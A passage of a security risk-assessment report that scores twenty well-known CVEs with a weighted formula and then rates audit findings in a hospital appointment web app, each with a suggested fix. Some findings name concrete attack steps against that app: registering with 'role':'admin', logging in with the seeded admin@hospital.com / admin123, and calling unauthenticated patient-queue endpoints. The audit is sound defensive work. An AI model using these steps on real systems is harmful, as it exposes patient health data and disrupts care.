**Risk Score \= (0.30×10)+(0.25×10)+(0.20×9)+(0.10×2)+(0.10×8)+(0.05×10)** **\= 3.00+2.50+1.80+0.20+0.80+0.50 \= 8.80 → 🔴 CRITICAL**

##

## **CVE-002 — Heartbleed (CVE-2014-0160)**

**Vendor:** OpenSSL · **Component:** TLS heartbeat · **CVSS:** 7.5 · **Type:** Memory Disclosure

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 8 | Simple crafted TLS packet; no auth; PoC public within hours of disclosure |
| I | 9 | Private keys, session tokens, passwords leaked from server memory |
| B | 9 | OpenSSL powered \~66% of HTTPS servers at disclosure |
| C | 3 | No runtime mitigation; ASLR does not help; only patch works |
| P | 9 | Patch released same day as public disclosure |
| T | 9 | Actively exploited by nation-state actors before and after disclosure |

**Risk Score \= (0.30×8)+(0.25×9)+(0.20×9)+(0.10×3)+(0.10×9)+(0.05×9)** **\= 2.40+2.25+1.80+0.30+0.90+0.45 \= 8.10 → 🔴 CRITICAL**

##

## **CVE-003 — EternalBlue (CVE-2017-0144)**

**Vendor:** Microsoft · **Component:** SMBv1 · **CVSS:** 8.1 · **Type:** RCE (Wormable)

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 9 | No authentication; remote network access only; MetaSploit module available |
| I | 10 | SYSTEM-level RCE; wormable — used by WannaCry to spread autonomously |
| B | 9 | SMBv1 enabled by default on all Windows versions up to Server 2016 |
| C | 4 | Blocking port 445 at perimeter helps; internal lateral movement still possible |
| P | 9 | MS17-010 patch released; SMBv1 can be disabled |
| T | 10 | WannaCry and NotPetya caused billions in damage; remains in active use |

**Risk Score \= (0.30×9)+(0.25×10)+(0.20×9)+(0.10×4)+(0.10×9)+(0.05×10)** **\= 2.70+2.50+1.80+0.40+0.90+0.50 \= 8.80 → 🔴 CRITICAL**

## **CVE-004 — Shellshock (CVE-2014-6271)**

**Vendor:** GNU · **Component:** Bash · **CVSS:** 10.0 · **Type:** RCE via Environment Variable

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 9 | HTTP headers passed to CGI scripts trigger Bash; widely reachable via web |
| I | 9 | RCE as web server user; pivot to full system common |
| B | 8 | Bash on all Unix/Linux; CGI web servers, DHCP clients, SSH ForceCommand |
| C | 3 | WAF rules help for known vectors; dozens of bypass variants discovered |
| P | 8 | Initial patch incomplete; full fix required multiple releases |
| T | 9 | Mass exploitation within hours; botnets formed same day |

**Risk Score \= (0.30×9)+(0.25×9)+(0.20×8)+(0.10×3)+(0.10×8)+(0.05×9)** **\= 2.70+2.25+1.60+0.30+0.80+0.45 \= 8.10 → 🔴 CRITICAL**

## **CVE-005 — ProxyLogon (CVE-2021-26855)**

**Vendor:** Microsoft · **Component:** Exchange Server · **CVSS:** 9.8 · **Type:** SSRF → RCE chain

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 9 | Pre-auth SSRF via crafted HTTP request to port 443; no credentials needed |
| I | 10 | Full Exchange compromise; all email access, credential dumping, lateral movement |
| B | 9 | Exchange Server in the majority of enterprises worldwide |
| C | 2 | No WAF rule covered all variants at disclosure; only patch effective |
| P | 8 | Emergency out-of-band patch released; complex to apply on older versions |
| T | 10 | Chinese APT (HAFNIUM) exploited as zero-day; mass exploitation followed |

**Risk Score \= (0.30×9)+(0.25×10)+(0.20×9)+(0.10×2)+(0.10×8)+(0.05×10)** **\= 2.70+2.50+1.80+0.20+0.80+0.50 \= 8.50 → 🔴 CRITICAL**

## **CVE-006 — Spring4Shell (CVE-2022-22965)**

**Vendor:** VMware · **Component:** Spring Framework · **CVSS:** 9.8 · **Type:** RCE via Data Binding

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 8 | Requires Spring MVC/WebFlux \+ JDK 9+; PoC public; crafted POST request |
| I | 9 | Web shell upload enabling full server RCE |
| B | 8 | Spring Framework in a large portion of enterprise Java applications |
| C | 4 | WAF rules available shortly post-disclosure; Java security manager partially helps |
| P | 8 | Patch released within 48 hours of disclosure |
| T | 8 | Rapid mass scanning; exploited by botnets within days |

**Risk Score \= (0.30×8)+(0.25×9)+(0.20×8)+(0.10×4)+(0.10×8)+(0.05×8)** **\= 2.40+2.25+1.60+0.40+0.80+0.40 \= 7.85 → 🟠 HIGH**

## **CVE-007 — PrintNightmare (CVE-2021-34527)**

**Vendor:** Microsoft · **Component:** Windows Print Spooler · **CVSS:** 8.8 · **Type:** LPE / RCE

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 8 | Requires low-privileged domain user; reliable exploit widely published |
| I | 9 | SYSTEM privileges; can install malicious print driver with admin rights |
| B | 8 | Print Spooler runs by default on all Windows servers and workstations |
| C | 5 | Disabling Spooler mitigates — but breaks printing; Group Policy partially helps |
| P | 7 | Multiple patch iterations; initial fix had bypass discovered within 24 hours |
| T | 8 | Immediately incorporated into ransomware toolkits |

**Risk Score \= (0.30×8)+(0.25×9)+(0.20×8)+(0.10×5)+(0.10×7)+(0.05×8)** **\= 2.40+2.25+1.60+0.50+0.70+0.40 \= 7.85 → 🟠 HIGH**

## **CVE-008 — Zerologon (CVE-2020-1472)**

**Vendor:** Microsoft · **Component:** Netlogon · **CVSS:** 10.0 · **Type:** Auth Bypass → Domain Takeover

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 10 | Cryptographic flaw in AES-CFB8; attack works reliably with \~256 attempts |
| I | 10 | Domain controller takeover; full Active Directory compromise in seconds |
| B | 10 | Active Directory is the identity backbone of virtually every Windows enterprise |
| C | 2 | No compensating control without patching; detection requires specific logging |
| P | 9 | Patch available; enforcement mode added in follow-up update |
| T | 9 | Immediately weaponized by ransomware groups including Ryuk |

**Risk Score \= (0.30×10)+(0.25×10)+(0.20×10)+(0.10×2)+(0.10×9)+(0.05×9)** **\= 3.00+2.50+2.00+0.20+0.90+0.45 \= 9.05 → 🔴 CRITICAL**

## **CVE-009 — BlueKeep (CVE-2019-0708)**

**Vendor:** Microsoft · **Component:** RDP · **CVSS:** 9.8 · **Type:** Pre-auth RCE (Wormable)

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 9 | No authentication; exposed RDP port; PoC and MetaSploit module available |
| I | 10 | SYSTEM-level RCE on Windows 7/2008; designated wormable |
| B | 8 | Millions of systems with RDP exposed to internet; common in legacy environments |
| C | 5 | Network Level Auth (NLA) mitigates on newer configs; block port 3389 |
| P | 9 | Patch released; Microsoft issued patch even for end-of-life Windows XP |
| T | 7 | PoC published but mass worm exploitation less severe than predicted |

**Risk Score \= (0.30×9)+(0.25×10)+(0.20×8)+(0.10×5)+(0.10×9)+(0.05×7)** **\= 2.70+2.50+1.60+0.50+0.90+0.35 \= 8.55 → 🔴 CRITICAL**

## **CVE-010 — Sudo Baron Samedit (CVE-2021-3156)**

**Vendor:** sudo · **Component:** sudoedit heap overflow · **CVSS:** 7.8 · **Type:** LPE to Root

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 7 | Requires local shell access; reliable heap overflow PoC; any user with sudo installed |
| I | 9 | Full root privileges on vulnerable Linux/macOS/BSD host |
| B | 8 | sudo installed on virtually all Linux servers and developer workstations |
| C | 4 | SELinux/AppArmor can limit impact; some configurations not vulnerable |
| P | 9 | Patch released; distributions shipped updates promptly |
| T | 6 | Used in post-compromise privilege escalation; not typically initial access |

**Risk Score \= (0.30×7)+(0.25×9)+(0.20×8)+(0.10×4)+(0.10×9)+(0.05×6)** **\= 2.10+2.25+1.60+0.40+0.90+0.30 \= 7.55 → 🟠 HIGH**

## **CVE-011 — Follina (CVE-2022-30190)**

**Vendor:** Microsoft · **Component:** MSDT/Office · **CVSS:** 7.8 · **Type:** RCE via Document

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 9 | Preview pane trigger; no macro needed; no Protected View bypass required |
| I | 8 | RCE in user context; pivot to admin with additional steps |
| B | 9 | Microsoft Office universally deployed across enterprise and government |
| C | 4 | MSDT URL handler can be disabled; some EDR detects the process chain |
| P | 8 | Patch eventually released after initial workaround-only period |
| T | 9 | Exploited as zero-day by nation-state actors before patch |

**Risk Score \= (0.30×9)+(0.25×8)+(0.20×9)+(0.10×4)+(0.10×8)+(0.05×9)** **\= 2.70+2.00+1.80+0.40+0.80+0.45 \= 8.15 → 🔴 CRITICAL**

## **CVE-012 — Outlook Zero-Click NTLM Leak (CVE-2023-23397)**

**Vendor:** Microsoft · **Component:** Outlook · **CVSS:** 9.8 · **Type:** Zero-Click Credential Theft

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 10 | Zero user interaction; receiving a calendar invite triggers NTLM auth to attacker |
| I | 8 | NTLM hash captured → pass-the-hash or offline crack → account compromise |
| B | 9 | Microsoft Outlook the dominant enterprise email client globally |
| C | 5 | Block outbound NTLM / SMB mitigates; Protected Users group helps |
| P | 9 | Patch released; clear mitigation guidance provided |
| T | 9 | Exploited by Russian APT28 (Fancy Bear) as zero-day prior to disclosure |

**Risk Score \= (0.30×10)+(0.25×8)+(0.20×9)+(0.10×5)+(0.10×9)+(0.05×9)** **\= 3.00+2.00+1.80+0.50+0.90+0.45 \= 8.65 → 🔴 CRITICAL**

## **CVE-013 — HTTP/2 Rapid Reset (CVE-2023-44487)**

**Vendor:** Multiple · **Component:** HTTP/2 implementation · **CVSS:** 7.5 · **Type:** DDoS Amplification

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 8 | Any client with HTTP/2 access; RST\_STREAM flood requires minimal resources |
| I | 7 | Service disruption; no data breach; largest DDoS on record at disclosure |
| B | 9 | HTTP/2 used by virtually all modern web servers, CDNs, cloud load balancers |
| C | 5 | Rate limiting on RST frames partially mitigates; CDN providers responded fast |
| P | 8 | Patches released by major vendors within days; coordination unprecedented |
| T | 9 | Already being exploited at record scale (398 million req/s) at disclosure |

**Risk Score \= (0.30×8)+(0.25×7)+(0.20×9)+(0.10×5)+(0.10×8)+(0.05×9)** **\= 2.40+1.75+1.80+0.50+0.80+0.45 \= 7.70 → 🟠 HIGH**

## **CVE-014 — F5 BIG-IP Auth Bypass (CVE-2022-1388)**

**Vendor:** F5 · **Component:** iControl REST API · **CVSS:** 9.8 · **Type:** Auth Bypass → RCE

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 9 | Crafted HTTP request bypasses authentication; no credentials required |
| I | 10 | Root on network appliance \= total network traffic control and lateral movement |
| B | 8 | F5 BIG-IP deployed in enterprise edge, financial, healthcare, government networks |
| C | 2 | Only workaround is blocking management port access; minimal WAF coverage |
| P | 8 | Patch released; CISA added to KEV catalogue same week |
| T | 8 | Mass exploitation within days; thousands of devices compromised |

**Risk Score \= (0.30×9)+(0.25×10)+(0.20×8)+(0.10×2)+(0.10×8)+(0.05×8)** **\= 2.70+2.50+1.60+0.20+0.80+0.40 \= 8.20 → 🔴 CRITICAL**

## **CVE-015 — Confluence OGNL Injection (CVE-2021-26084)**

**Vendor:** Atlassian · **Component:** Confluence Server · **CVSS:** 9.8 · **Type:** Pre-Auth RCE

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 9 | Unauthenticated in some configurations; OGNL injection via widget parameters |
| I | 9 | Full RCE; access to all wiki content, credentials stored in Confluence |
| B | 8 | Confluence the dominant enterprise wiki/collaboration tool globally |
| C | 3 | Limited WAF detection; Atlassian provided a script to check exposure |
| P | 8 | Patch released with urgent advisory |
| T | 8 | Mass exploitation within 72 hours of PoC publication |

**Risk Score \= (0.30×9)+(0.25×9)+(0.20×8)+(0.10×3)+(0.10×8)+(0.05×8)** **\= 2.70+2.25+1.60+0.30+0.80+0.40 \= 8.05 → 🔴 CRITICAL**

## **CVE-016 — MSHTML RCE (CVE-2021-40444)**

**Vendor:** Microsoft · **Component:** MSHTML/ActiveX · **CVSS:** 8.8 · **Type:** RCE via Office Docs

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 8 | User must open a crafted Office document; no macro prompt required |
| I | 8 | RCE in user context; downloads and executes cab-packaged malware |
| B | 9 | MSHTML/Internet Explorer engine present on all Windows with Office |
| C | 5 | Protected View blocks if enabled; some EDR solutions detect execution chain |
| P | 8 | Patch released in monthly Patch Tuesday cycle |
| T | 8 | Actively exploited in targeted espionage attacks before patch |

**Risk Score \= (0.30×8)+(0.25×8)+(0.20×9)+(0.10×5)+(0.10×8)+(0.05×8)** **\= 2.40+2.00+1.80+0.50+0.80+0.40 \= 7.90 → 🟠 HIGH**

## **CVE-017 — Text4Shell (CVE-2022-42889)**

**Vendor:** Apache · **Component:** Commons Text · **CVSS:** 9.8 · **Type:** RCE via String Interpolation

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 7 | Requires application to call StringSubstitutor with attacker input; less common pattern |
| I | 9 | RCE if trigger code path reached; full server compromise |
| B | 6 | Apache Commons Text used widely but far less embedded than Log4j |
| C | 4 | WAF rules available post-disclosure; some default configs not vulnerable |
| P | 8 | Patch released promptly; migration straightforward |
| T | 5 | PoC published; active exploitation significantly lower than Log4Shell |

**Risk Score \= (0.30×7)+(0.25×9)+(0.20×6)+(0.10×4)+(0.10×8)+(0.05×5)** **\= 2.10+2.25+1.20+0.40+0.80+0.25 \= 7.00 → 🟠 HIGH**

## **CVE-018 — Cisco IOS XE Zero-Day (CVE-2023-20198)**

**Vendor:** Cisco · **Component:** IOS XE Web UI · **CVSS:** 10.0 · **Type:** Unauth RCE / Privilege Escalation

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 10 | No authentication; HTTP request to management interface; trivially exploitable |
| I | 10 | Level 15 (root) access on network infrastructure; full traffic interception |
| B | 9 | Cisco IOS XE powers enterprise, ISP, and carrier-grade routing globally |
| C | 1 | Disable HTTP/HTTPS server is the only mitigation; breaks management |
| P | 6 | Patch delayed several days after active exploitation discovered |
| T | 10 | Actively exploited as zero-day; tens of thousands compromised within days |

**Risk Score \= (0.30×10)+(0.25×10)+(0.20×9)+(0.10×1)+(0.10×6)+(0.05×10)** **\= 3.00+2.50+1.80+0.10+0.60+0.50 \= 8.50 → 🔴 CRITICAL**

## **CVE-019 — MOVEit SQL Injection (CVE-2023-34362)**

**Vendor:** Progress Software · **Component:** MOVEit Transfer · **CVSS:** 9.8 · **Type:** Pre-Auth SQLi → RCE

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 9 | Pre-auth SQL injection via HTTP; no credentials; reliable at scale |
| I | 10 | Full file exfiltration; healthcare, finance, government data stolen |
| B | 9 | MOVEit used specifically in regulated industries for sensitive file transfer |
| C | 2 | Only mitigation is blocking HTTP/HTTPS access; breaks product entirely |
| P | 8 | Patch released by Progress Software; CISA KEV listed immediately |
| T | 10 | Cl0p ransomware gang exploited 1,000+ organisations; one of 2023's worst |

**Risk Score \= (0.30×9)+(0.25×10)+(0.20×9)+(0.10×2)+(0.10×8)+(0.05×10)** **\= 2.70+2.50+1.80+0.20+0.80+0.50 \= 8.50 → 🔴 CRITICAL**

##

## **CVE-020 — regreSSHion (CVE-2024-6387)**

**Vendor:** OpenBSD · **Component:** OpenSSH sshd · **CVSS:** 8.1 · **Type:** Unauthenticated RCE (Race Condition)

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 6 | Race condition requires \~10,000 connection attempts; not reliable but achievable |
| I | 9 | Root RCE on SSH server if race won; complete host compromise |
| B | 10 | OpenSSH sshd runs on virtually every Linux/Unix server worldwide |
| C | 5 | LoginGraceTime 0 fully mitigates; unusual but safe configuration |
| P | 9 | Patch released in OpenSSH 9.8p1; distributions shipped quickly |
| T | 6 | PoC released; active exploitation limited by reliability constraints |

**Risk Score \= (0.30×6)+(0.25×9)+(0.20×10)+(0.10×5)+(0.10×9)+(0.05×6)** **\= 1.80+2.25+2.00+0.50+0.90+0.30 \= 7.75 → 🟠 HIGH**

## **CT-001 — Hardcoded JWT Secret Key**

**File:** backend/auth.py:12 · **CT Severity:** Critical

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 9 | Source code access (e.g. public GitHub) yields the key immediately; token forgery via jwt.encode trivial |
| I | 10 | Forge any user's JWT → authenticate as any patient, doctor, or admin; complete auth bypass |
| B | 10 | JWT is the sole authentication mechanism for the entire application |
| C | 2 | No compensating control; all tokens universally compromised once key is known |
| P | 9 | Fix is moving one string to os.getenv() — minutes of work |
| T | 8 | Automated secret-scanning bots continuously scrape public GitHub repos |

**Risk Score \= (0.30×9)+(0.25×10)+(0.20×10)+(0.10×2)+(0.10×9)+(0.05×8)** **\= 2.70+2.50+2.00+0.20+0.90+0.40 \= 8.70 → 🔴 CRITICAL**

##

## **CT-002 — Missing HTTPS/TLS Encryption**

**Files:** frontend/nginx.conf:2, docker-compose.yml:14 · **CT Severity:** Critical

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 8 | Requires same-network position (hospital Wi-Fi, ISP); passive sniffing tools freely available |
| I | 9 | All JWT tokens, credentials, and PHI transmitted in cleartext; HIPAA violation |
| B | 9 | Affects every data exchange in the application; healthcare context amplifies |
| C | 3 | VPN partially mitigates for internal users only; external patients unprotected |
| P | 8 | Let's Encrypt certificates are free; nginx TLS config is well-documented |
| T | 7 | Network-layer interception common in targeted attacks on healthcare facilities |

**Risk Score \= (0.30×8)+(0.25×9)+(0.20×9)+(0.10×3)+(0.10×8)+(0.05×7)** **\= 2.40+2.25+1.80+0.30+0.80+0.35 \= 7.90 → 🟠 HIGH**

**Framework note:** CT report rated Critical; TAF scores High because E=8 (network position required) reduces pure exploitability weight. Fix remains urgent.

##

## **CT-003 — User Role Manipulation via Registration**

**Files:** backend/routes/auth\_routes.py:22, backend/schemas.py:12 · **CT Severity:** Critical

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 10 | Single HTTP POST with "role":"admin" — zero prerequisites, zero skill required |
| I | 10 | Instant admin account; full access to all patient PHI, user management, system config |
| B | 10 | Compromises the entire RBAC model; every protected resource becomes accessible |
| C | 1 | Absolutely no server-side validation; UserCreate.role is a free str field |
| P | 9 | Force role='patient' in auth\_routes.py — a one-line fix |
| T | 7 | Registration field tampering is a standard attacker reconnaissance step |

**Risk Score \= (0.30×10)+(0.25×10)+(0.20×10)+(0.10×1)+(0.10×9)+(0.05×7)** **\= 3.00+2.50+2.00+0.10+0.90+0.35 \= 8.85 → 🔴 CRITICAL**

## **CT-004 — Default Credentials in Seed Data**

**File:** backend/seed.py:21–47 · **CT Severity:** High

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 8 | Credentials visible in public source; try admin@hospital.com / admin123 against login |
| I | 9 | Admin credential → full system compromise, all PHI accessible |
| B | 9 | Admin account controls user management, doctor management, all appointment data |
| C | 3 | No first-login password change enforcement; no production seed guard |
| P | 8 | Add ENVIRONMENT check to seed.py; enforce password on first login |
| T | 7 | Default credential attacks are automated; tools like Hydra use default lists |

**Risk Score \= (0.30×8)+(0.25×9)+(0.20×9)+(0.10×3)+(0.10×8)+(0.05×7)** **\= 2.40+2.25+1.80+0.30+0.80+0.35 \= 7.90 → 🟠 HIGH**

## **CT-005 — IDOR in Doctor Queue and Appointment Access**

**File:** backend/routes/doctor\_routes.py:38–88 · **CT Severity:** High

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 10 | No auth at all — GET /api/doctors/1/queue returns patient data with zero credentials |
| I | 8 | Patient names, appointment times, medical priorities (EMERGENCY/URGENT) exposed |
| B | 9 | PHI disclosure in healthcare context \= direct HIPAA violation |
| C | 1 | No compensating control whatsoever on these endpoints |
| P | 9 | Add Depends(get\_current\_user) — one-line fix per endpoint |
| T | 7 | Automated scanners detect unauthenticated endpoints in crawl phase |

**Risk Score \= (0.30×10)+(0.25×8)+(0.20×9)+(0.10×1)+(0.10×9)+(0.05×7)** **\= 3.00+2.00+1.80+0.10+0.90+0.35 \= 8.15 → 🔴 CRITICAL**

**Framework note:** CT report rated High; TAF upgrades to Critical because E=10 (completely unauthenticated) and PHI context (B=9). This is the highest-exploitation-ease finding in the set.

##

## **CT-006 — JWT Token Stored in localStorage**

**Files:** frontend/src/context/AuthContext.jsx:20–21, frontend/src/services/api.js:6 · **CT Severity:** High

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 6 | Requires an XSS vulnerability to steal; React JSX provides baseline XSS resistance |
| I | 7 | Token theft \= account takeover; 8-hour window; no server-side revocation |
| B | 8 | Patient medical records, appointments, and actions accessible with stolen token |
| C | 5 | React JSX auto-escapes; no XSS currently identified; partial control |
| P | 7 | Migrate to httpOnly cookies requires backend \+ frontend rework — moderate effort |
| T | 6 | XSS-to-localStorage-theft is a documented attack chain |

**Risk Score \= (0.30×6)+(0.25×7)+(0.20×8)+(0.10×5)+(0.10×7)+(0.05×6)** **\= 1.80+1.75+1.60+0.50+0.70+0.30 \= 6.65 → 🟠 HIGH**

## **CT-007 — Missing Authorization on Cancel Appointment**

**File:** backend/routes/appointment\_routes.py:133–147 · **CT Severity:** High

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 8 | Any authenticated patient; appointment IDs are sequential integers — trivial to enumerate |
| I | 7 | Mass cancellation \= denial of care; disrupts hospital scheduling operations |
| B | 8 | Patient care disruption in a medical environment carries safety implications |
| C | 3 | check\_in() has the correct ownership check; cancel() is missing it entirely |
| P | 9 | Copy the ownership check from check\_in() — a 3-line fix |
| T | 6 | Targeted patient harassment or mass DoS of appointment system |

**Risk Score \= (0.30×8)+(0.25×7)+(0.20×8)+(0.10×3)+(0.10×9)+(0.05×6)** **\= 2.40+1.75+1.60+0.30+0.90+0.30 \= 7.25 → 🟠 HIGH**

## **CT-008 — Missing Rate Limiting on Auth Endpoints**

**File:** backend/routes/auth\_routes.py:12–47 · **CT Severity:** High

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 9 | Unlimited requests; login/register callable indefinitely from any IP |
| I | 6 | Brute-force success → account compromise; email enumeration also possible |
| B | 7 | Any user account can be targeted; admin accounts especially valuable |
| C | 3 | No rate limiting anywhere in the stack; no lockout mechanism |
| P | 7 | slowapi integration is moderate effort; lockout logic adds complexity |
| T | 8 | Credential stuffing and brute-force are the most automated attack categories |

**Risk Score \= (0.30×9)+(0.25×6)+(0.20×7)+(0.10×3)+(0.10×7)+(0.05×8)** **\= 2.70+1.50+1.40+0.30+0.70+0.40 \= 7.00 → 🟠 HIGH**

##

## **CT-009 — No Database Encryption at Rest**

**Files:** backend/database.py:4, docker-compose.yml:6–7 · **CT Severity:** High

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 4 | Requires container or host-level access first — secondary exploitation step |
| I | 9 | Complete PHI database accessible in plaintext if file obtained |
| B | 10 | All patient records, credentials, medical notes — maximum healthcare data sensitivity |
| C | 4 | Docker volume permissions and Linux file system provide minimal barrier |
| P | 5 | SQLCipher requires significant plumbing; full-disk encryption on host is easier |
| T | 5 | Database file theft common post-compromise; requires prior infrastructure access |

**Risk Score \= (0.30×4)+(0.25×9)+(0.20×10)+(0.10×4)+(0.10×5)+(0.05×5)** **\= 1.20+2.25+2.00+0.40+0.50+0.25 \= 6.60 → 🟠 HIGH**

## **CT-010 — Overly Permissive CORS Policy**

**File:** backend/main.py:15–21 · **CT Severity:** High

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 5 | Bearer header auth prevents direct CSRF; requires XSS or social engineering for real impact |
| I | 6 | Data access and request forgery if chained with XSS; standalone impact limited |
| B | 7 | Any patient data could be accessed in a successful chained attack |
| C | 5 | Bearer token auth partially mitigates the CSRF angle inherently |
| P | 8 | Change allow\_origins=\["\*"\] to a domain list — trivial |
| T | 5 | CORS misconfiguration is commonly scanned for; exploitability depends on chaining |

**Risk Score \= (0.30×5)+(0.25×6)+(0.20×7)+(0.10×5)+(0.10×8)+(0.05×5)** **\= 1.50+1.50+1.40+0.50+0.80+0.25 \= 5.95 → 🟡 MEDIUM**

**Framework note:** CT report rated High; TAF scores Medium because the Bearer auth mechanism significantly limits the CSRF attack surface. Fix is still recommended.

## **CT-011 — WebSocket Connection Without Authentication**

**File:** backend/routes/queue\_routes.py:8–16 · **CT Severity:** High

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 9 | Connect to ws://host/ws/queue/1 — zero credentials needed; any WebSocket client works |
| I | 8 | Real-time patient names, EMERGENCY/URGENT priority labels broadcast to anyone |
| B | 9 | Live PHI stream; medical priority \= health status disclosure \= HIPAA violation |
| C | 1 | No control exists at all; manager.connect() accepts all without verification |
| P | 7 | Token query-param validation requires moderate backend rework |
| T | 6 | Unauthenticated WebSocket endpoints found by API-focused scanners |

**Risk Score \= (0.30×9)+(0.25×8)+(0.20×9)+(0.10×1)+(0.10×7)+(0.05×6)** **\= 2.70+2.00+1.80+0.10+0.70+0.30 \= 7.60 → 🟠 HIGH**

##

## **CT-012 — Excessive JWT Token Expiration (480 min)**

**File:** backend/auth.py:14 · **CT Severity:** Medium

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 5 | Requires token theft via another vulnerability first; not standalone |
| I | 7 | 8-hour unauthorized access window; logout is client-side only, token remains valid |
| B | 8 | Patient medical records and actions accessible throughout the full window |
| C | 3 | No server-side token revocation; no Redis token blacklist |
| P | 8 | Reduce expiry \+ implement refresh token pattern — moderate effort |
| T | 5 | Token theft scenarios depend on pre-existing XSS or network access |

**Risk Score \= (0.30×5)+(0.25×7)+(0.20×8)+(0.10×3)+(0.10×8)+(0.05×5)** **\= 1.50+1.75+1.60+0.30+0.80+0.25 \= 6.20 → 🟠 HIGH**

**Framework note:** CT report rated Medium; TAF upgrades to High because the healthcare context (B=8) and absence of revocation (C=3) combine to create significant persistent access risk.

## **CT-013 — Hardcoded Database Connection String**

**File:** backend/database.py:4 · **CT Severity:** Medium

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 2 | No credentials in the SQLite connection string; only filename exposed |
| I | 2 | Discloses hospital.db filename; prevents env-override — operational issue not security |
| B | 4 | Configuration concern; no sensitive data embedded in the string itself |
| C | 7 | Nothing sensitive to steal; SQLite file path is benign information |
| P | 9 | os.getenv('DATABASE\_URL', 'sqlite:///./hospital.db') — one-line fix |
| T | 2 | Not a meaningful attack vector on its own |

**Risk Score \= (0.30×2)+(0.25×2)+(0.20×4)+(0.10×7)+(0.10×9)+(0.05×2)** **\= 0.60+0.50+0.80+0.70+0.90+0.10 \= 3.60 → 🟡 MEDIUM**

## **CT-014 — Missing Auth on Doctor Schedule Modification**

**File:** backend/routes/doctor\_routes.py:91–122 · **CT Severity:** Medium

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 7 | Requires authenticated doctor account; role check exists but user-level check missing |
| I | 6 | Schedule manipulation causes queue disruption and operational chaos |
| B | 7 | Hospital scheduling integrity directly affects patient care delivery |
| C | 5 | require\_role("doctor","admin") present — partial control; missing ownership check |
| P | 8 | Add doctor.user\_id \== current\_user.id check — a 3-line addition |
| T | 4 | Primarily an insider/malicious-doctor threat scenario |

**Risk Score \= (0.30×7)+(0.25×6)+(0.20×7)+(0.10×5)+(0.10×8)+(0.05×4)** **\= 2.10+1.50+1.40+0.50+0.80+0.20 \= 6.50 → 🟠 HIGH**

**Framework note:** CT report rated Medium; TAF scores High because B=7 (healthcare operations) and a complete owned doctor account is sufficient to disrupt any colleague's schedule.

##

## **CT-015 — Missing Security Headers**

**Files:** frontend/nginx.conf, backend/main.py · **CT Severity:** Medium

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 5 | Requires another attack (XSS, clickjacking) to exploit; headers are a defence layer |
| I | 5 | Absence enables clickjacking, amplifies XSS, allows protocol downgrade |
| B | 7 | HIPAA compliance mandates security controls; healthcare regulatory context |
| C | 4 | React JSX provides partial XSS protection; no other header compensation |
| P | 9 | Add 5 add\_header lines to nginx.conf — trivial |
| T | 5 | Missing headers detected by automated scanners; often chained with other attacks |

**Risk Score \= (0.30×5)+(0.25×5)+(0.20×7)+(0.10×4)+(0.10×9)+(0.05×5)** **\= 1.50+1.25+1.40+0.40+0.90+0.25 \= 5.70 → 🟡 MEDIUM**

##

## **CT-016 — Password Hash Exposure in Database \[FP\]**

**Files:** backend/auth.py:16–21, backend/models.py:38 · **CT Severity:** Medium

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 2 | Requires database file access first — CT-009 is the prerequisite |
| I | 4 | Bcrypt hashes are intentionally one-way; only weak/default passwords crackable |
| B | 8 | Patient credentials — high sensitivity in healthcare |
| C | 8 | bcrypt **is** the compensating control; passlib applies unique salt per hash |
| P | 9 | Already using the correct algorithm — no fix needed for this specific finding |
| T | 3 | Hash cracking post-DB-dump; attack is already covered by CT-004 and CT-009 |

**Risk Score \= (0.30×2)+(0.25×4)+(0.20×8)+(0.10×8)+(0.10×9)+(0.05×3)** **\= 0.60+1.00+1.60+0.80+0.90+0.15 \= 5.05 → 🟡 MEDIUM \[FP — Duplicate of CT-004/CT-009\]**

## **CT-017 — Race Condition in Queue Position Assignment**

**File:** backend/routes/appointment\_routes.py:26–64 · **CT Severity:** Medium

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 6 | Concurrent check-ins needed; naturally occurs in busy hospital periods |
| I | 5 | Queue position corruption; patients see wrong wait times; potential missed turns |
| B | 7 | Queue accuracy is central to patient flow management in a hospital |
| C | 4 | SQLite serializes single-writer access partially; concurrent reads can still diverge |
| P | 6 | DB row locking (with\_for\_update()) requires careful transaction redesign |
| T | 3 | Unlikely to be intentionally targeted; occurs accidentally under load |

**Risk Score \= (0.30×6)+(0.25×5)+(0.20×7)+(0.10×4)+(0.10×6)+(0.05×3)** **\= 1.80+1.25+1.40+0.40+0.60+0.15 \= 5.60 → 🟡 MEDIUM**

## **CT-018 — TOCTOU in Appointment Creation**

**File:** backend/routes/appointment\_routes.py:73–96 · **CT Severity:** Medium

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 7 | Concurrent booking under normal patient load; no special effort needed |
| I | 6 | Doctor overbooking; max\_patients\_per\_day never enforced; patient harm risk |
